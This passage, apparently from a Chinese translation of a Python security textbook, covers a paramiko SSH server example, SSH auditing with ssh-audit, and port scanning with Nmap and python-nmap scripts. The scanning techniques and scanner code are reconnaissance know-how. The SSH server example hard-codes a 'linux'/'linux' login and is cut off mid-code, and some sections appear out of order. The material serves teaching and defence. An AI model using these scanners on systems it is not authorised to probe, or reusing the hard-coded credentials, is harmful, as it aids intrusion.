bin drwxr-xr-x  1 0  0  12288 27 Mar 00:16 bin
boot drwxr-xr-x  1 0  0  4096 27 Mar 00:17 boot
cdrom drwxrwxr-x  1 0  0  4096 26 Mar 22:58 cdrom
dev drwxr-xr-x  1 0  0  4500 10 Jul 18:09 dev
etc drwxr-xr-x  1 0  0  12288 09 Jul 19:57 etc
home drwxr-xr-x  1 0  0  4096 27 Mar 00:17 home
...
```

在这里，我们可以看到在请求与 localhost 上的服务器建立数据连接后，它如何返回远程目录中的所有文件。

现在你已经了解了使用 paramiko 和 pysftp 模块连接和从 SSH 服务器传输文件的基础知识，让我们继续学习如何使用 paramiko 实现 SSH 服务器。

## 使用 paramiko 实现 SSH 服务器

在以下示例中，我们将使用 paramiko 库通过 SSH 协议加密流量来实现我们自己的 SSH 服务器。你可以在 `paramiko` 文件夹内的 `SSH_Server.py` 文件中找到以下代码。

首先，我们回顾 SSH 服务器的代码：

```python
import socket, paramiko, threading, sys
import getpass

if len(sys.argv) != 3:
    print("usage SSH_Server.py <interface> <port>")
    exit()

class SSH_Server(paramiko.ServerInterface):
    def check_channel_request(self, kind, chanid):
        if kind == 'session':
            return paramiko.OPEN_SUCCEEDED
        return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

    def check_auth_password(self, username, password):
        if (username == 'linux') and (password == 'linux'):
            return paramiko.AUTH_SUCCESSFUL
        return paramiko.AUTH_FAILED
```

paramiko 包提供了一个名为 `ServerInterface` 的类，允许你实现一个基本的 SSH 服务器。在之前的代码中，我们在 `check_auth_password()` 方法中实现了一个基于代码中嵌入的用户名和密码的认证机制。

接下来，目标是使用 Python 中可用的 socket 模块创建一个 TCP 服务器，以接受客户端的连接，然后创建一个 Paramiko Transport 对象来管理和加密该 TCP 连接。代码如下：

```python
try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((sys.argv[1], int(sys.argv[2])))
    sock.listen(100)
    print('[+] Listening on port ', str(sys.argv[2]))
    client, addr = sock.accept()
    print("Input connection")
    transport = paramiko.Transport(client)
    transport.load_server_moduli()
    server_key = paramiko.RSAKey(filename='/home/linux/.ssh/id_rsa')
    key_password = getpass.getpass(prompt='Enter password for RSA key file: ')
```

## 检查SSH服务器的安全性

如果我们需要验证SSH服务器的配置，有两种选择：

-   通过审查SSH配置文件，并将文件与CIS等基准进行比较
-   使用ssh-audit，这是一个用Python编写的脚本，它将允许我们提取有关协议配置的大量信息

在本节中，我们将介绍**ssh-audit**，https://pypi.org/project/ssh-audit，一个用Python编写的开源工具，它扫描SSH服务器配置，并将指示我们应用的不同配置是否安全。该工具的主要功能是它可以审计SSH服务器的每个部分。例如，它将能够检测登录横幅以及我们是否使用不安全的协议（如SSH1）。

在通信加密级别，它能够验证密钥交换算法、主机的公钥、通信已建立时的对称加密以及身份验证消息。一旦你分析了这些参数中的每一个，你将获得一份完整的报告，指示此选项自何时起可用、是否已被移除或禁用，以及是否安全。

## 安装和执行ssh-audit

安装此工具最简单直接的方法是使用PyPI仓库，使用以下命令：

```
$ pip install ssh-audit
```

如果你使用基于Debian的Linux发行版，可以使用以下命令安装ssh-audit：

```
$ apt-get install ssh-audit
```

另一种安装此工具的方法是通过GitHub仓库中的源代码：https://github.com/jtesta/ssh-audit。运行脚本和测试服务器的最快方法是直接用Python运行它，并将要分析的服务器的域名或IP地址作为位置参数提供：

```
$ python ssh-audit.py <domain>
```

要从命令行使用此工具，我们可以指定一些参数，其中可以突出显示：

-   -1, --ssh1：强制使用ssh版本1
-   -2, --ssh2：强制使用ssh版本2
-   -4, --ipv4：启用IPv4
-   -6, --ipv6：启用IPv6
-   -p, --port=<port>：要连接的端口
-   -b, --batch：批处理输出
-   -v, --verbose：详细输出
-   -l, --level=<level>：最低输出级别（info | warn | fail）

我们可以使用以下命令分析我们的本地主机SSH服务器：

```
$ ssh-audit.py -v localhost
```

此外，我们可以审计外部域名服务器，例如scanme.nmap.org，如下所示：

```
$ ssh-audit.py scanme.nmap.org
```

在以下截图中，我们可以看到当某个算法不安全、弱或安全时，工具将如何用不同颜色标记输出：

![](img/94718076aff7986b25e38f5571b77c9e_303_0.png)

通过这种方式，我们可以快速识别必须停下来解决服务器安全问题的地方。它提供的另一个功能是允许我们根据算法信息显示所使用的SSH版本：

![](img/94718076aff7986b25e38f5571b77c9e_304_0.png)

图7.2：执行ssh-audit

此脚本在输出中显示以下信息：

-   我们使用的协议和软件版本
-   密钥交换算法
-   主机算法
-   加密算法
-   消息认证算法（哈希）
-   关于如何处理特定算法的建议

当某个算法不安全、弱或安全时，该工具将用不同颜色标记，以便我们可以快速识别必须干预的地方以尽快修复它。在报告工具输出中，我们看到它如何显示正在使用的算法以及推荐使用的算法：

```
# algorithm recommendations (for OpenSSH 7.2)
(rec) -ecdh-sha2-nistp521 -- kex algorithm to remove
(rec) -ecdh-sha2-nistp384 -- kex algorithm to remove
(rec) -ecdh-sha2-nistp256 -- kex algorithm to remove
(rec) -diffie-hellman-group14-sha1 -- kex algorithm to remove
(rec) -ecdsa-sha2-nistp256 -- key algorithm to remove
(rec) -hmac-sha2-512 -- mac algorithm to remove
(rec) -umac-128@openssh.com -- mac algorithm to remove
(rec) -hmac-sha2-256 -- mac algorithm to remove
(rec) -umac-64@openssh.com -- mac algorithm to remove
(rec) -hmac-sha1 -- mac algorithm to remove
(rec) -hmac-sha1-etm@openssh.com -- mac algorithm to remove
(rec) -umac-64-etm@openssh.com -- mac algorithm to remove
```

如果我们有兴趣更改服务器的默认配置，可以通过配置文件进行。例如，我们可以更改默认端口并禁用服务器横幅：

```
$ sudo nano /etc/ssh/sshd_config
Port 12000
PrintMotd no
Banner /dev/null
```

同样重要的是考虑配置文件的权限，以确保维持最小权限原则：

```
$ sudo chown -R root:root /etc/ssh
$ sudo chmod 700 /etc/ssh
$ sudo chmod 600 /etc/ssh/ssh_host_rsa_key
$ sudo chmod 600 /etc/ssh/ssh_host_dsa_key
$ sudo chmod 600 /etc/ssh/ssh_host_ecdsa_key
$ sudo chmod 600 /etc/ssh/ssh_host_ed25519_key
$ sudo chmod 644 /etc/ssh/ssh_host_rsa_key.pub
$ sudo chmod 644 /etc/ssh/ssh_host_dsa_key.pub
$ sudo chmod 644 /etc/ssh/ssh_host_ecdsa_key.pub
$ sudo chmod 644 /etc/ssh/ssh_host_ed25519_key.pub
$ sudo chmod 600 /etc/ssh/sshd_config
```

请记住，要使更改生效，我们需要重启SSH服务器：

```
$ sudo service ssh restart
```

一旦分析了SSH-Audit工具，我们就可以分析其他允许我们验证SSH服务器安全性的在线工具，其中可以重点介绍**Rebex SSH Check**工具。

## Rebex SSH Check

**Rebex SSH Check** (https://sshcheck.com) 是一项服务，允许扫描服务器密钥交换算法和对称加密算法，以及我们当前在分析的SSH服务器上配置的MAC算法：

![](img/94718076aff7986b25e38f5571b77c9e_306_0.png)

在本节中，我们分析了如何使用ssh-audit和其他在线工具（如Rebex SSH check）来审计SSH服务器的安全性。通过使用这些工具审计我们的SSH服务器，我们可以确保服务器的安全性得到维护。

## 总结

本章的目标之一是分析允许我们连接到FTP、SFTP和SSH服务器的模块。在本章中，我们遇到了几个用于与远程系统交互的网络协议和Python库。最后，我们回顾了一些用于审计SSH服务器安全性的工具。从安全角度来看，通过使用我们在本章讨论的模块和工具，你现在已具备充分的能力来检查服务器的安全级别，以最小化潜在攻击者的暴露面。

在下一章中，我们将探索用于使用Nmap扫描器的编程包，并获取有关服务器上运行的服务和漏洞的更多信息。

## 问题

在结束之际，这里列出了一些问题，供你测试对本章内容的掌握程度。你可以在*附录*的*评估*部分找到答案：

1.  我们需要使用ftplib中的哪个方法来下载文件，以及需要执行哪个FTP命令？
2.  paramiko模块的哪个方法允许我们连接到SSH服务器，以及需要哪些参数（主机、用户名和/或密码）？
3.  paramiko模块的哪个方法允许我们打开一个会话，以便随后执行命令？
4.  使用paramiko执行命令的指令是什么，响应格式是什么？
5.  告知paramiko在首次连接时接受服务器密钥而不中断会话或提示用户的指令是什么？

## 延伸阅读

在以下链接中，你可以找到更多关于上述工具以及与从Web服务器提取信息相关的其他工具的信息：

- ftplib: https://docs.python.org/3/library/ftplib.html
- paramiko: https://www.paramiko.org
- pysftp: https://pysftp.readthedocs.io/en/latest/pysftp.html

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_308_0.png)

# 8 使用Nmap扫描器

本章描述了如何使用python-nmap作为Nmap的包装器来执行网络扫描，以收集有关网络、主机以及该主机上运行的服务的信息。python-nmap提供了一个特定模块，以便更好地控制扫描网络的过程，以检测特定机器或服务器上的开放端口和暴露的服务。

本章将涵盖以下主题：

- 介绍使用Nmap进行端口扫描
- 使用python-nmap进行端口扫描
- 使用python-nmap进行同步和异步扫描
- 使用Nmap脚本发现服务和漏洞
- 使用在线服务进行端口扫描

## 技术要求

为了充分利用本章内容，你需要在本地计算机上安装Python发行版，并具备一些关于HTTP协议的基础知识。我们将使用Python 3.10版本，可从https://www.python.org/downloads获取。

本章的示例和源代码可在GitHub仓库https://github.com/PacktPublishing/Python-for-Security-and-Networking中找到。

查看以下视频以查看实际代码：https://packt.link/Chapter08。

本章需要在你的操作系统中安装Nmap程序和python-nmap模块。你可以通过官方网址https://nmap.org/download.html安装Nmap。你可以使用操作系统的包管理工具进行安装。以下是在基于Debian的Linux操作系统中使用Python 3.10安装此模块的快速指南，使用以下命令：

```
$ sudo apt-get install python3.10
$ sudo apt-get install python3-setuptools
$ sudo pip3.10 install python-nmap
```

## 介绍使用Nmap进行端口扫描

让我们首先回顾一下用于端口扫描的Nmap工具及其支持的主要扫描类型。在第一节中，我们将了解Nmap作为一个端口扫描器，它允许我们分析在特定主机上运行的端口和服务。

一旦你识别出网络中的不同主机，下一步就是对每个已识别的主机执行端口扫描。支持通信协议的计算机使用端口来建立它们之间的连接。为了支持与多个应用程序的不同通信，端口用于区分同一主机或服务器上的各种通信。

例如，Web服务器可以使用**超文本传输协议（HTTP）**来提供对网页的访问，默认使用TCP端口号80。**文件传输协议（FTP）**和**简单邮件传输协议（SMTP）**分别使用端口21和25。

对于每个唯一的IP地址，协议端口号由一个16位数字标识，通常是0-65,535端口范围内的一个数字。端口号和IP地址的组合提供了通信的完整地址。根据通信方向，需要源地址和目标地址（IP地址和端口组合）。

## 使用nmap的扫描类型

Nmap是网络安全领域最重要的项目之一。这个端口扫描器已成为渗透测试任务的瑞士军刀。当安全研究人员想要检查目标在服务层面的暴露情况时，他们几乎总是从执行端口扫描开始，以查看哪些端口是开放的，正在使用哪个操作系统，甚至正在使用特定服务的哪个版本。

Nmap目前是扫描本地网络内主机的最佳程序，尽管它也允许我们检查给定的IPv4或IPv6主机是否正在运行。

从https://nmap.org/download.html网站，我们可以根据我们使用的操作系统下载此工具的最新版本。如果我们从控制台终端执行Nmap工具，我们可以看到它提供的所有选项：

```
$ nmap
Nmap 7.92 ( https://nmap.org )
Usage: nmap [Scan Type(s)] [Options] {target specification}
TARGET SPECIFICATION:
  Can pass hostnames, IP addresses, networks, etc.
  Ex: scanme.nmap.org, microsoft.com/24, 192.168.0.1; 10.0.0-255.1-254
HOST DISCOVERY:
  -sL: List Scan - simply list targets to scan
  -sn: Ping Scan - disable port scan
  -Pn: Treat all hosts as online -- skip host discovery
  -PS/PA/PU/PY[portlist]: TCP SYN/ACK, UDP or SCTP discovery to given ports
  -PE/PP/PM: ICMP echo, timestamp, and netmask request discovery probes
SCAN TECHNIQUES:
  -sS/sT/sA/sW/sM: TCP SYN/Connect()/ACK/Window/Maimon scans
  -sU: UDP Scan
  -sN/sF/sX: TCP Null, FIN, and Xmas scans
  --scanflags <flags>: Customize TCP scan flags
  -sI <zombie host[:probeport]>: Idle scan
  -sY/sZ: SCTP INIT/COOKIE-ECHO scans
  -sO: IP protocol scan
  -b <FTP relay host>: FTP bounce scan
```

在前面的输出中，我们可以看到nmap提供的主要扫描技术：

- **sT（TCP连接扫描）：** 这是通常用于检测端口是开放还是关闭的选项。使用此选项，如果服务器在发送带有SYN标志的数据包时响应一个包含ACK标志的数据包，则端口是开放的。
- **sS（TCP隐蔽扫描）：** 这是一种基于TCP连接扫描的扫描类型，区别在于端口上的连接不是完全建立的。此选项包括在检查带有SYN标志启用的数据包之前检查目标的响应数据包。如果目标响应一个包含RST标志的数据包，那么你可以检查端口是开放还是关闭。

## 使用 python-nmap 进行端口扫描

在本节中，我们将回顾用于 Python 端口扫描的 python-nmap 模块。我们将学习 python-nmap 模块如何使用 Nmap，以及它为何是优化针对特定目标、域名、网络或 IP 地址的发现服务任务的非常有用的工具。

**python-nmap** 是一个主要功能为发现特定主机开放哪些端口或服务进行监听的工具。此外，对于系统管理员或计算机安全顾问来说，当涉及到自动化渗透测试过程和网络故障排除时，它也是一个完美的工具。

除了能够扫描给定网段的主机和端口外，它还提供了了解目标机器正在使用特定服务（如 SSH 或 FTP）的哪个版本的可能性。它还允许我们借助 **Nmap 脚本引擎** (NSE) 运行高级脚本，以自动化不同类型的攻击或检测目标机器上的易受攻击的服务。

你可以在以下仓库中访问项目的源代码：https://bitbucket.org/xacl/python-nmap/src/master。此外，你可以在以下 URL 找到关于项目的文档：https://xael.org/pages/python-nmap-en.html。

现在，你可以导入 python-nmap 模块以获取 nmap 版本和此模块中可用的类。通过以下命令，我们调用 Python 解释器来查看 python-nmap 提供的各种方法和函数：

```
>>> import nmap
>>> nmap.__version__
'0.7.1'
>>> dir(nmap)
['ET', 'PortScanner', 'PortScannerAsync', 'PortScannerError',
'PortScannerHostDict', 'PortScannerTimeout', 'PortScannerYield',
'Process', '__author__', '__builtins__', '__cached__', '__doc__', '__
file__', '__last_modification__', '__loader__', '__name__', '__package__',
'__path__', '__spec__', '__version__', 'convert_nmap_output_to_encoding',
'csv', 'io', 'nmap', 'os', 're', 'shlex', 'subprocess', 'sys']
```

一旦我们验证了安装，我们就可以开始扫描特定主机。我们需要实例化一个 PortScanner 类的对象，以便我们可以访问 scan() 方法。理解进程、方法或对象如何工作的一个好方法是使用 dir() 方法来找出此类中可用的方法：

```
>>> port_scan = nmap.PortScanner()
>>> dir(port_scan)
['_PortScanner__process', '__class__', '__delattr__', '__dict__', '__
dir__', '__doc__', '__eq__', '__format__', '__ge__', '__getattribute__',
'__getitem__', '__gt__', '__hash__', '__init__', '__init_subclass__',
'__le__', '__lt__', '__module__', '__ne__', '__new__', '__reduce__',
'__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__
subclasshook__', '__weakref__', '_nmap_last_output', '_nmap_path', '_nmap_
subversion_number', '_nmap_version_number', '_scan_result', 'all_hosts',
'analyse_nmap_xml_scan', 'command_line', 'csv', 'get_nmap_last_output',
'has_host', 'listscan', 'nmap_version', 'scan', 'scaninfo', 'scanstats']
```

在前面的输出中，我们可以看到在实例化此类的对象时可以使用的 PortScanner 类中可用的属性和方法。通过帮助命令，我们可以获取有关 scan() 方法的信息。

如果我们执行 help(port_scan.scan) 命令，我们可以看到 PortScanner 类中的 scan 方法接收三个参数：主机、端口以及与扫描类型相关的参数：

```
>>> help(port_scan.scan)
Help on method scan in module nmap.nmap:
scan(hosts='127.0.0.1', ports=None, arguments='-sV', sudo=False) method of
nmap.nmap.PortScanner instance
    Scan given hosts
    May raise PortScannerError exception if nmap output was not xml
    Test existance of the following key to know
    if something went wrong : ['nmap']['scaninfo']['error']
    If not present, everything was ok.
    :param hosts: string for hosts as nmap use it 'scanme.nmap.org' or
    '198.116.0-255.1-127' or '216.163.128.20/20'
    :param ports: string for ports as nmap use it '22,53,110,143-4564'
    :param arguments: string of arguments for nmap '-sU -sX -sC'
    :param sudo: launch nmap with sudo if True
    :returns: scan_result as dictionary
```

此时，我们可以使用 scan('ip', 'ports') 方法执行我们的第一次扫描，其中第一个参数是 IP 地址，第二个是端口列表，第三个（可选）是扫描选项。在下面的示例中，对 scanme.nmap.org 域名在 22-443 范围内的端口执行扫描。使用 -sV 参数，我们在调用扫描时执行 nmap 以检测服务和版本：

```
>>> portScanner = nmap.PortScanner()
>>> results = portScanner.scan('scanme.nmap.org', '22-443','-sV')
>>> results
{'nmap': {'command_line': 'nmap -oX - -p 22-443 -sV scanme.nmap.
org', 'scaninfo': {'tcp': {'method': 'connect', 'services': '22-
443'}}, 'scanstats': {'timestr': 'Sun Jan 15 19:26:53 2023', 'elapsed':
'16.81', 'uphosts': '1', 'downhosts': '0', 'totalhosts': '1'}}, 'scan':
{'45.33.32.156': {'hostnames': [{'name': 'scanme.nmap.org', 'type':
'user'}, {'name': 'scanme.nmap.org', 'type': 'PTR'}], 'addresses':
{'ipv4': '45.33.32.156'}, 'vendor': {}, 'status': {'state': 'up',
'reason': 'syn-ack'}, 'tcp': {22: {'state': 'open', 'reason': 'syn-
```

- **sU (UDP 扫描)**：这是一种基于 UDP 协议的扫描类型，其中发送一个 UDP 数据包以确定端口是否开放。如果响应是另一个 UDP 数据包，则表示端口是开放的。如果响应返回一个类型为 3（目标不可达）的 **Internet 控制消息协议 (ICMP)** 数据包，则端口未开放。
- **sA (TCP ACK 扫描)**：这种类型的扫描让我们知道目标机器是否运行了任何类型的防火墙。此扫描选项向目标机器发送一个带有 ACK 标志激活的数据包。如果远程机器响应一个带有 RST 标志激活的数据包，则可以确定该端口未被任何防火墙过滤。如果我们没有从远程机器收到响应，则可以确定有防火墙过滤发送到指定端口的数据包。
- **sN (TCP NULL 扫描)**：这是一种向目标机器发送不带任何标志的 TCP 数据包的扫描类型。如果远程机器返回有效响应，则可以确定端口是开放的。否则，如果远程机器返回 RST 标志，我们可以说端口是关闭的。
- **sF (TCP FIN 扫描)**：这是一种向目标机器发送带有 FIN 标志的 TCP 数据包的扫描类型。如果远程机器返回响应，则可以确定端口是开放的。如果远程机器返回 RST 标志，我们可以说端口是关闭的。
- **sX (TCP XMAS 扫描)**：这是一种向目标机器发送带有 PSH、FIN 或 URG 标志的 TCP 数据包的扫描类型。如果远程机器返回有效响应，则可以确定端口是开放的。如果远程机器返回 RST 标志，我们可以说端口是关闭的。如果我们在响应中获得 ICMP 类型 3 数据包，则端口被过滤。

默认扫描类型可能因运行它的用户而异，这是由于允许在扫描期间发送数据包的权限不同。扫描类型之间的区别在于从目标机器返回的数据包以及它们避免被安全系统（如防火墙或入侵检测系统）检测到的能力。

例如，带有 -sS (TCP SYN 扫描) 选项的命令需要以特权方式执行 nmap，因为这种类型的扫描需要原始套接字/原始数据包权限。但是，带有 -sT (TCP connect 扫描) 选项的命令不需要原始套接字，nmap 可以以非特权方式执行。

> 你可以使用 nmap -h 选项命令或访问 https://nmap.org/book/man-port-scanning-techniques.html 以了解更多关于 Nmap 支持的端口扫描技术。Nmap 还提供了一个称为 Zenmap (https://nmap.org/zenmap) 的图形界面，它是 Nmap 引擎上的简化界面。

Nmap 的默认行为使用包含常用端口的默认端口列表执行端口扫描。对于每个端口，它返回有关端口状态和该端口上运行的服务的信息。此时，Nmap 将端口分为以下状态：

- **Open**：此状态表示有一个服务正在此端口上监听连接。
- **Closed**：这表示此端口上没有运行服务。
- **Filtered**：这表示未收到数据包，无法确定状态。
- **Unfiltered**：这表示收到了数据包，但无法确定状态。

总之，python-nmap 模块作为执行此类任务的主要模块而出现。此模块有助于以编程方式操作 Nmap 的扫描结果，以自动化端口扫描任务。

'ack', 'name': 'ssh', 'product': 'OpenSSH', 'version': '6.6.1p1 Ubuntu 2ubuntu2.13', 'extrainfo': 'Ubuntu Linux; protocol 2.0', 'conf': '10', 'cpe': 'cpe:/o:linux:linux_kernel'}, 80: {'state': 'open', 'reason': 'syn-ack', 'name': 'http', 'product': 'Apache httpd', 'version': '2.4.7', 'extrainfo': '(Ubuntu)', 'conf': '10', 'cpe': 'cpe:/a:apache:http_server:2.4.7'}}}}}

之前的输出表明，我们正在扫描的目标运行的是Ubuntu操作系统，IP地址是45.33.32.156，并且开放了22和80端口。

## 使用nmap提取信息

Nmap提供了更高效地提取信息的功能。例如，我们可以获取关于主机名、IP地址、扫描结果、协议和主机状态的信息：

```
>>> portScanner.all_hosts()
['45.33.32.156']
>>> portScanner.scaninfo()
{'tcp': {'method': 'connect', 'services': '22-443'}}
>>> portScanner['45.33.32.156'].all_protocols()
['tcp']
>>> portScanner['45.33.32.156'].hostnames()
[{'name': 'scanme.nmap.org', 'type': 'user'}, {'name': 'scanme.nmap.org', 'type': 'PTR'}]
>>> portScanner['45.33.32.156'].state()
'up'
```

通过`command_line()`方法，我们可以看到使用nmap工具执行的nmap命令：

```
>>> portScanner.command_line()
'nmap -oX - -p 22-443 -sV scanme.nmap.org'
```

Nmap提供了一个`--open`选项来显示开放的端口，因此你可以像这样包含它：

```
>>> portScanner.scan('scanme.nmap.org', '21,22,80,443', '-v --open')
{'nmap': {'command_line': 'nmap -oX - -p 21,22,80,443 -v --open scanme.nmap.org', 'scaninfo': {'tcp': {'method': 'connect', 'services': '21-22,80,443'}}, 'scanstats': {'timestr': 'Sun Jan 15 23:36:01 2023', 'elapsed': '0.63', 'uphosts': '1', 'downhosts': '0', 'totalhosts': '1'}}, 'scan': {'45.33.32.156': {'hostnames': [{'name': 'scanme.nmap.org', 'type': 'user'}, {'name': 'scanme.nmap.org', 'type': 'PTR'}], 'addresses': {'ipv4': '45.33.32.156'}, 'vendor': {}, 'status': {'state': 'up', 'reason': 'syn-ack'}, 'tcp': {22: {'state': 'open', 'reason': 'syn-ack', 'name': 'ssh', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}, 80: {'state': 'open', 'reason': 'syn-ack', 'name': 'http', 'product': '', 'version': '', 'extrainfo': '', 'conf': '3', 'cpe': ''}}}}
```

我们也可以通过`csv()`方法以更易读的格式获取所有这些数据。

```
>>> portScanner.csv()
'host;hostname;hostname_
type;protocol;port;name;state;product;extrainfo;reason;version;conf;cpe\r\nn45.33.32.156;scanme.nmap.org;user;tcp;22;ssh;open;;syn-ack;;3;\r\nn45.33.32.156;scanme.nmap.org;PTR;tcp;22;ssh;open;;syn-ack;;3;\r\nn45.33.32.156;scanme.nmap.org;user;tcp;80;http;open;;syn-ack;;3;\r\nn45.33.32.156;scanme.nmap.org;PTR;tcp;80;http;open;;syn-ack;;3;\r\n'
```

以下脚本尝试使用python-nmap执行扫描，并在参数中指定以下条件：

- 扫描端口列表：21, 22, 23, 25, 80
- 扫描方法中的`-n`选项，用于不进行DNS解析

你可以在`Nmap_port_scanner.py`文件中找到以下代码：

```
import nmap
portScanner = nmap.PortScanner()
host_scan = input('Host scan: ')
portlist="21,22,23,25,80"
portScanner.scan(hosts=host_scan, arguments='-n -p'+portlist)
print(portScanner.command_line())
hosts_list = [(x, portScanner[x]['status']['state']) for x in portScanner.
all_hosts()]
for host, status in hosts_list:
    print(host, status)
for protocol in portScanner[host].all_protocols():
    print('Protocol : %s' % protocol)
    listport = portScanner[host]['tcp'].keys()
    for port in listport:
        print('Port : %s State : %s' % (port,portScanner[host][protocol]
[port]['state']))
```

在前面的脚本中，我们使用`all_protocols()`方法来分析portScanner结果中找到的每个协议。我们继续执行脚本：

```
$ python Nmap_port_scanner.py
Host scan: scanme.nmap.org
nmap -oX - -n -p21,22,23,25,80 scanme.nmap.org
45.33.32.156 up
Protocol : tcp
Port : 21 State : closed
Port : 22 State : open
Port : 23 State : closed
Port : 25 State : closed
Port : 80 State : open
```

在前面的输出中，我们可以看到正在分析的端口的状态。类似地，我们可以通过指定域名并指示端口范围来执行扫描。你可以在`PortScannerRange.py`文件中找到以下代码：

```
import nmap
import socket
print("-----------" * 6)
print('          Scanner with Nmap: ')
print("-----------" * 6)
domain = input ('Domain: ')
port_range = input ('Port range: ')
ip_address = socket.gethostbyname(domain)
print("-----------" * 6)
print("          Scanning the host with ip address: " + ip_address)
print("-----------" * 6)
nm = nmap.PortScanner()
nm.scan(ip_address, port_range)
for host in nm.all_hosts():
    print("      Host : %s (%s)" % (host,ip_address))
    print("      State : %s" % nm[host].state())
    for protocol in nm[host].all_protocols():
        print("-----------" * 6)
        print("      Protocols : %s" % protocol)
        lport = nm[host][protocol].keys()
        for port in lport:
            print("    Port : %s \t State : %s" %(port, nm[host][protocol][port]['state']))
```

运行上述脚本时，我们可以使用域名来执行扫描，并指定我们感兴趣分析的端口范围。

```
$ python PortScannerRange.py
-------------------------------------------------------------------
                Scanner with Nmap:
-------------------------------------------------------------------
Domain: scanme.nmap.org
Port range: 70-80
-------------------------------------------------------------------
        Scanning the host with ip address: 45.33.32.156
-------------------------------------------------------------------
    Host : 45.33.32.156 (45.33.32.156)
    State : up
-------------------------------------------------------------------
    Protocols : tcp
    Port : 70    State : closed
    Port : 71    State : closed
    Port : 72    State : closed
    Port : 73    State : closed
    Port : 74    State : closed
    Port : 75    State : closed
    Port : 76    State : closed
    Port : 77    State : closed
    Port : 78    State : closed
    Port : 79    State : closed
    Port : 80    State : open
```

现在你知道如何使用python-nmap来执行特定端口列表的扫描了，让我们继续学习使用此模块的不同扫描模式。

## 使用python-nmap进行同步和异步扫描

在本节中，我们将回顾python-nmap模块中支持的扫描模式。此模块允许自动化端口扫描任务，并可以以两种方式执行扫描：同步和异步：

- 使用**同步**模式时，每次扫描一个端口，都必须完成扫描才能继续下一个端口。
- 使用**异步**模式时，我们可以同时对不同端口执行扫描，并且可以定义一个回调函数，该函数将在特定端口的扫描完成时执行。在此函数内部，我们可以执行额外的操作，例如检查端口状态或为特定服务（HTTP、FTP或MySQL）启动Nmap脚本。

让我们更详细地逐一了解这些模式，并尝试实现它们。

## 实现同步扫描

在下面的示例中，我们正在实现一个`NmapScanner`类，该类允许我们扫描作为参数传递的IP地址和端口列表。你可以在`NmapScanner.py`文件中找到以下代码：

```
import optparse
import nmap
class NmapScanner:
    def __init__(self):
        self.portScanner = nmap.PortScanner()
    def nmapScan(self, ip_address, port):
        self.portScanner.scan(ip_address, port)
        self.state = self.portScanner[ip_address]['tcp'][int(port)]['state']
        print(" [+] Executing command: ", self.portScanner.command_line())
        print(" [+] " + ip_address + " tcp/" + port + " " + self.state)
```

在前面的代码中，我们添加了管理输入参数所需的配置。我们执行一个循环，处理参数发送的每个端口，并调用`NmapScanner`类的`nmapScan(ip, port)`方法。以下代码的下一部分代表我们管理脚本参数的主函数：

```
def main():
```

parser = optparse.OptionParser("usage%prog " + "--ip_address <目标IP地址> --ports <目标端口>")
parser.add_option('--ip_address', dest = 'ip_address', type = 'string', help = '请指定目标IP地址。')
parser.add_option('--ports', dest = 'ports', type = 'string', help = '请指定目标端口，多个端口用逗号分隔。')
(options, args) = parser.parse_args()
if (options.ip_address == None) | (options.ports == None):
    print('[-] 你必须指定一个目标IP地址和一个或多个目标端口。')
    exit(0)
ip_address = options.ip_address
ports = options.ports.split(',')
for port in ports:
    NmapScanner().nmapScan(ip_address, port)
if __name__ == "__main__":
    main()

使用 `-h` 选项，我们可以看到脚本接受的选项：

```
$ python NmapScanner.py -h
Usage: usageNmapScanner.py --ip_address <目标IP地址> --ports <目标端口>
Options:
  -h, --help            显示此帮助信息并退出
  --ip_address=IP_ADDRESS
                        请指定目标IP地址。
  --ports=PORTS         请指定目标端口，多个端口用逗号分隔。
```

如果我们使用对应于 scanme.nmap.org 域名的主机 45.33.32.156 以及端口 21, 22, 23, 25, 80 执行前面的脚本，输出可能如下：

```
$ python NmapScanner.py --ip_address 45.33.32.156 --ports 21,22,23,25,80
[+] 正在执行命令:  nmap -oX - -p 21 -sV 45.33.32.156
[+] 45.33.32.156 tcp/21 关闭
[+] 正在执行命令:  nmap -oX - -p 22 -sV 45.33.32.156
[+] 45.33.32.156 tcp/22 开放
[+] 正在执行命令:  nmap -oX - -p 23 -sV 45.33.32.156
[+] 45.33.32.156 tcp/23 关闭
[+] 正在执行命令:  nmap -oX - -p 25 -sV 45.33.32.156
[+] 45.33.32.156 tcp/25 关闭
[+] 正在执行命令:  nmap -oX - -p 80 -sV 45.33.32.156
[+] 45.33.32.156 tcp/80 开放
```

除了执行端口扫描并将结果返回到控制台，我们还可以将结果以 CSV 格式输出。你可以在 NmapScannerCSV.py 文件中找到以下代码：

```
import optparse
import nmap
import csv
class NmapScannerCSV:
    def __init__(self):
        self.portScanner = nmap.PortScanner()
    def nmapScanCSV(self, host, ports):
        try:
            print("正在检查端口 "+ str(ports) + " ............")
            self.portScanner.scan(host, arguments='-n -p'+ports)
            print("[*] 正在执行命令: %s" % self.portScanner.command_line())
            print(self.portScanner.csv())
            print("主机摘要",host)
            with open('csv_file.csv', mode='w') as csv_file:
                csv_writer = csv.writer(csv_file, delimiter=',')
                csv_writer.writerow(['主机', '协议', '端口', '状态'])
                for x in self.portScanner.csv().split("\n")[1:-1]:
                    splited_line = x.split(";")
                    host = splited_line[0]
                    protocol = splited_line[5]
                    port = splited_line[4]
                    state = splited_line[6]
                    print("协议:",protocol,"端口:",port,"状态:",state)
                    csv_writer.writerow([host, protocol, port, state])
        except Exception as exception:
            print("连接 " + host + " 进行端口扫描时出错" ,exception)
```

在前面代码的第一部分，我们使用了 portScanner 对象的 csv() 方法，该方法以易于收集信息的格式返回扫描结果。其思路是获取每一行 CSV 数据，以获取关于主机、协议、端口和状态的信息。接下来的代码部分代表了我们用于管理脚本参数的主函数：

```
def main():
    parser = optparse.OptionParser("usage%prog " + "--host <目标主机> --ports <目标端口>")
    parser.add_option('--host', dest = 'host', type = 'string', help = '请指定目标主机。')
    parser.add_option('--ports', dest = 'ports', type = 'string', help = '请指定目标端口，多个端口用逗号分隔。')
    (options, args) = parser.parse_args()
    if (options.host == None) | (options.ports == None):
        print('[-] 你必须指定一个目标主机和一个或多个目标端口。')
        exit(0)
    host = options.host
    ports = options.ports
